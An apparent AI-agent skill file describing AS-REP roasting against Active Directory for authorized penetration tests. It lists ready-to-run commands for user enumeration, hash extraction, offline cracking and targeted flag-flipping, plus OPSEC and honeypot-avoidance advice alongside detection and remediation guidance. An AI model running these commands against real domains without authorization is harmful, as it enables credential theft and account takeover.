---
name: godmode-asreproasting
description: "AS-REP roasting for authorized AD engagements: find accounts with Kerberos pre-authentication disabled (DONT_REQ_PREAUTH / userAccountControl 0x400000), request AS-REP responses and extract the encrypted blob (Rubeus, GetNPUsers.py, NetExec), then crack offline with hashcat mode 18200 ($krb5asrep$). Covers credential-less roasting from a username list, targeted AS-REP roasting via GenericWrite/GenericAll (flip DONT_REQ_PREAUTH), RC4 vs AES AS-REPs, user-enumeration via Kerberos error codes, OPSEC, and honeypot awareness. Load when you have (or can build) a domain user list and want passwords without needing valid credentials first."
version: "1.2.0"
last_verified: "2026-12-25"
category: active-directory
surface: "On-prem Active Directory (Kerberos)"
severity: high
difficulty: intermediate
triggers:
  - "asreproasting"
  - "as-rep roast"
  - "GetNPUsers"
  - "kerberos pre-auth disabled"
  - "DONT_REQ_PREAUTH"
  - "hashcat 18200"
  - "roast without credentials"
  - "krb5asrep"
tags:
  - active-directory
  - kerberos
  - credential-access
  - offline-cracking
mitre:
  - T1558.004
  - T1087.002
  - T1078.002
cwe:
  - CWE-262
  - CWE-521
tools:
  - rubeus
  - impacket-GetNPUsers
  - netexec
  - hashcat
  - john
prerequisites:
  - godmode-rules-of-engagement
  - godmode-ad-recon
related:
  - godmode-kerberoasting
  - godmode-ad-acl-abuse
  - godmode-netexec
authorization: required
sources:
  - title: "harmj0y — Roasting AS-REPs"
    url: "https://blog.harmj0y.net/activedirectory/roasting-as-reps/"
    kind: research
  - title: "The Hacker Recipes — AS-REP roasting"
    url: "https://www.thehacker.recipes/ad/movement/kerberos/asreproast"
    kind: research
  - title: "Impacket GetNPUsers.py"
    url: "https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py"
    kind: tool
  - title: "Rubeus — GhostPack"
    url: "https://github.com/GhostPack/Rubeus"
    kind: tool
  - title: "hashcat — example hashes (mode 18200)"
    url: "https://hashcat.net/wiki/doku.php?id=example_hashes"
    kind: docs
  - title: "MITRE ATT&CK — AS-REP Roasting (T1558.004)"
    url: "https://attack.mitre.org/techniques/T1558/004/"
    kind: standard
  - title: "HackTricks — ASREPRoast"
    url: "https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/asreproast"
    kind: research
---

# AS-REP Roasting — Offensive Methodology

Kerberos pre-authentication proves you know the password *before* the KDC issues an AS-REP. When an account has pre-auth **disabled** (`DONT_REQ_PREAUTH`), anyone can ask the KDC for that account's AS-REP, and part of the response is encrypted with a key derived from the account's password — crackable offline. Unlike Kerberoasting, this needs **no valid domain credentials**: a username (or a list you can enumerate) is enough. It is the first thing to try with only a user list and no password.

> **Authorization:** Enumerating users and requesting AS-REPs is low-noise but must be in scope. Offline cracking of recovered hashes and any use of cracked credentials require written authorization. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Build or obtain a username list** (from recon, RID cycling, OSINT, breach data, or an authenticated LDAP pull).
2. **Find no-preauth accounts** — authenticated LDAP filter if you have creds; blind GetNPUsers against the list if you don't.
3. **Request AS-REPs** and extract `$krb5asrep$` hashes (GetNPUsers.py / Rubeus / NetExec).
4. **Crack offline** with hashcat mode **18200**.
5. **Validate** and pivot (now you have a credential → full `godmode-ad-recon` BloodHound run, spray, etc.).
6. **If you have write access** to a user but no roastable accounts → **targeted AS-REP roasting** (flip the flag).

---

## Finding No-Preauth Accounts

### Authenticated (you already have a credential)

```powershell
# PowerView
Get-DomainUser -PreauthNotRequired | select samaccountname,useraccountcontrol
```

```bash
# ldapsearch: UAC bit DONT_REQ_PREAUTH = 0x400000 = 4194304
ldapsearch -x -H ldap://DC_IP -D 'user@domain.local' -w pass -b 'DC=domain,DC=local' \
  '(&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304))' sAMAccountName
# NetExec one-liner (enumerate + roast)
nxc ldap DC_IP -u user -p pass --asreproast asrep.txt
```

### Unauthenticated (only a username list)

This is the AS-REP roasting superpower: no creds required.

```bash
# Try every username; impacket requests AS-REP and prints the hash for no-preauth accounts
GetNPUsers.py domain.local/ -dc-ip DC_IP -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt
# Single known user
GetNPUsers.py domain.local/svc-legacy -dc-ip DC_IP -no-pass -format hashcat
```

Where do usernames come from with no creds? RID cycling via null/guest (`nxc smb DC_IP -u guest -p '' --rid-brute`), Kerbrute user enumeration (below), OSINT (LinkedIn → `first.last`), and breach-corpus name lists.

---

## User Enumeration via Kerberos (feeds the list)

The KDC returns distinct errors for valid vs invalid principals **before** pre-auth, so you can enumerate usernames without creds and without touching SMB/LDAP.

```bash
# Kerbrute: validate which names exist (quiet, Kerberos-only)
kerbrute userenum -d domain.local --dc DC_IP users.txt
```

- `KDC_ERR_PREAUTH_REQUIRED` → **valid** user (pre-auth enabled).
- `KDC_ERR_C_PRINCIPAL_UNKNOWN` → user does not exist.
- A straight **AS-REP returned** (no error) → **valid AND no-preauth** = immediately roastable.

Kerbrute can also do a cautious password spray; keep it under the lockout threshold (see `godmode-netexec`).

---

## Requesting & Extracting AS-REPs

### Rubeus (Windows, domain context)

```powershell
# Roast all no-preauth accounts the domain exposes
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt
# Target one account
Rubeus.exe asreproast /user:svc-legacy /format:hashcat /nowrap
```

### Impacket GetNPUsers.py (Linux / remote) — see commands above

### NetExec (bulk)

```bash
nxc ldap DC_IP -u user -p pass --asreproast asrep.txt
```

**Hash format:** `$krb5asrep$23$user@DOMAIN:<blob>`. The `23` is RC4 (etype 23). Some accounts return AES AS-REPs (etype 17/18) — see below.

---

## Encryption Types

| etype | Algorithm | hashcat mode | Speed | Notes |
|---|---|---|---|---|
| 23 | RC4-HMAC (`$krb5asrep$23$`) | **18200** | Fast | Default; key = NT hash |
| 17 | AES128 (`$krb5asrep$17$`) | **32100** | Slow | Appears when account/domain enforces AES |
| 18 | AES256 (`$krb5asrep$18$`) | **32200** | Slow | Appears when account/domain enforces AES |

RC4 AS-REPs crack fast; AES ones (PBKDF2, salted) are much slower — prioritize weak-password candidates. hashcat **18200** is RC4 (etype 23) AS-REP only; AES AS-REPs use **32100** (AES128, etype 17) or **32200** (AES256, etype 18) in current hashcat. John's `krb5asrep` format handles the RC4 and AES variants.

---

## Cracking Offline (hashcat)

```bash
hashcat -m 18200 asrep.txt rockyou.txt -r rules/best64.rule -O -w 3
# John
john --format=krb5asrep --wordlist=rockyou.txt asrep.txt
```

No-preauth accounts are frequently **legacy service accounts, appliances, or old integrations** set up by admins who disabled pre-auth for a broken client — so themed wordlists (`<App>2019!`, vendor defaults, product names) hit often.

---

## Targeted AS-REP Roasting (flip the flag)

If you have **`GenericAll`/`GenericWrite`/`WriteProperty` (write userAccountControl)** over a victim (BloodHound edge → `godmode-ad-acl-abuse`), you can *enable* `DONT_REQ_PREAUTH` on that account, roast it, crack it, then restore the flag.

```powershell
# PowerView: set DONT_REQ_PREAUTH, roast, then clear it
Set-DomainObject -Identity victim -XOR @{useraccountcontrol=4194304}
Rubeus.exe asreproast /user:victim /format:hashcat /nowrap
Set-DomainObject -Identity victim -XOR @{useraccountcontrol=4194304}   # toggle back
```

```bash
# Impacket: modify UAC via rpc/ldap, then GetNPUsers; or use bloodyAD
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add uac victim -f DONT_REQ_PREAUTH
GetNPUsers.py domain.local/victim -dc-ip DC_IP -no-pass -format hashcat
bloodyAD -u attacker -p pass -d domain.local --host DC_IP remove uac victim -f DONT_REQ_PREAUTH
```

Always **restore the original UAC state** — leaving pre-auth disabled is both a lasting weakness you introduced and a detectable artifact (Event 4738).

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| ongoing | **Credential-less roasting** from an enumerated user list | Any domain with ≥1 no-preauth account | the distinguishing strength vs Kerberoasting |
| ongoing | **Kerberos user enumeration** (PREAUTH_REQUIRED vs PRINCIPAL_UNKNOWN) | All DCs | Kerbrute; builds the list, pre-auth not needed |
| ongoing | **Targeted AS-REP roasting** via write-UAC after an ACL win | Writable users | chains from `godmode-ad-acl-abuse` |
| ongoing | **Decoy no-preauth honeypots** | Mature blue teams | roasting one = high-fidelity alert; triage first |
| ongoing | **"Spray then roast"** — a confirmed valid username list from Kerberos user-enum feeds both AS-REP roast and low-and-slow spray | All DCs | Kerbrute does both; combine credential-less phases |
| ongoing | **AS-REP of accounts with SPNs** — a no-preauth account that also has an SPN can be roasted via the AS exchange (`Rubeus kerberoast /nopreauth`) as well as AS-REP roasted | Rare combo | cross-reference with `godmode-kerberoasting` |

AS-REP roasting is a configuration/credential-hygiene issue, not a patchable CVE.

---

## Command Arsenal

The commands above cover the common path. The **full, copy-paste command arsenal** — credential-less and authenticated roasting (GetNPUsers/Rubeus/NetExec variants), username-list construction (RID cycling, Kerbrute userenum, LDAP pulls, OSINT patterns), per-etype hashcat/John invocations, targeted flag-flip chains (PowerView/bloodyAD/Impacket), and BloodHound Cypher to triage no-preauth accounts — is in [`arsenal.md`](arsenal.md). Load it when you need the full set.

## Bypass Playbook / OPSEC

AS-REP roasting leaves distinctive Kerberos telemetry (4768 pre-auth-type 0) and the user-enumeration phase is noisy if sloppy. The full OPSEC playbook — throttling and curating the enum list to avoid a `PRINCIPAL_UNKNOWN` flood, RC4-vs-AES AS-REP realism, honeypot/no-preauth-decoy fingerprinting, targeted-flip cleanup, and tying each phase to its detection — is in [`bypasses.md`](bypasses.md).

---

## Proving Impact (Safe PoC)

- Prove it by **recovering one password** and showing the account exists, is enabled, and (ideally) has useful access. Redact the plaintext.
- Note whether creds were needed (credential-less roasting is a stronger finding) and how the username list was built.
- Don't pivot with the cracked account beyond authorized scope; the crackable no-preauth account is the finding.

## Detection / Defender View

- **Event 4768** (Kerberos AS ticket/TGT requested) with **Pre-Authentication Type `0`** (none) is the core signal — a legitimate login almost always shows pre-auth. Hunt for 4768 with pre-auth type 0, especially in bursts or from unusual sources.
- **Encryption type `0x17` (RC4)** in 4768 for AES-capable accounts = downgrade indicator.
- **User-enumeration pattern:** many 4768 **failures** (`KDC_ERR_C_PRINCIPAL_UNKNOWN` / `0x6`) from one source in a short window = Kerbrute-style enumeration.
- **Targeted roasting tell:** Event **4738** (user account changed) toggling `Don't Require Preauth` on/off within minutes.
- **Honeytoken:** a decoy enabled user with pre-auth disabled, a strong random password, and alerting on its 4768 pre-auth-type-0 — cheap and high fidelity.

## Remediation

- **Enable Kerberos pre-authentication** on every account (it is the default; find and fix the exceptions — `Get-DomainUser -PreauthNotRequired`). There is rarely a legitimate reason to disable it.
- **Enforce AES / disable RC4** so any AS-REP that is returned is slow to crack.
- **Strong, long, random passwords** on legacy/service accounts most likely to have pre-auth disabled; move them to managed accounts.
- **Monitor 4768** for pre-auth-type-0 and RC4, and **4738** for preauth-flag flips.
- **Protected Users** group (forces AES, blocks RC4) for sensitive accounts.

## Engagement Cheatsheet

```bash
# 0. Build a user list (no creds)
nxc smb DC_IP -u guest -p '' --rid-brute 10000 | awk -F'\\' '{print $2}' | awk '{print $1}' > users.txt
kerbrute userenum -d domain.local --dc DC_IP users.txt
# 1. Roast without creds
GetNPUsers.py domain.local/ -dc-ip DC_IP -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt
# 1b. Or authenticated bulk
nxc ldap DC_IP -u user -p pass --asreproast asrep.txt
# 2. Crack
hashcat -m 18200 asrep.txt rockyou.txt -r rules/best64.rule -O
# 3. Targeted (after an ACL win): flip DONT_REQ_PREAUTH, roast, restore
# 4. Validate credential -> re-run godmode-ad-recon with the new identity
```

## Pitfalls & OPSEC

- **No no-preauth accounts = nothing to roast.** Modern domains often have zero; pivot to Kerberoasting or spraying.
- **Clock skew** >5 min breaks AS requests — sync to the DC.
- **Triage first** — a too-perfect no-preauth "service" account may be a honeypot; roasting it alerts the blue team.
- **Clean up targeted flips** (restore UAC) — don't leave pre-auth disabled on a victim.
- **RC4 vs AES:** if you only get AES AS-REPs, expect slow cracking; focus on obviously weak candidates.
- **User enumeration is noisy if sloppy** — thousands of `PRINCIPAL_UNKNOWN` failures stand out; use a curated list and throttle.

## Key References

- ATT&CK: T1558.004 (AS-REP Roasting), T1087.002, T1078.002.
- harmj0y — Roasting AS-REPs — https://blog.harmj0y.net/activedirectory/roasting-as-reps/
- The Hacker Recipes — AS-REP roasting — https://www.thehacker.recipes/ad/movement/kerberos/asreproast
- Impacket GetNPUsers.py — https://github.com/fortra/impacket
- Rubeus — https://github.com/GhostPack/Rubeus
- hashcat example hashes (18200) — https://hashcat.net/wiki/doku.php?id=example_hashes
- HackTricks — ASREPRoast — https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/asreproast
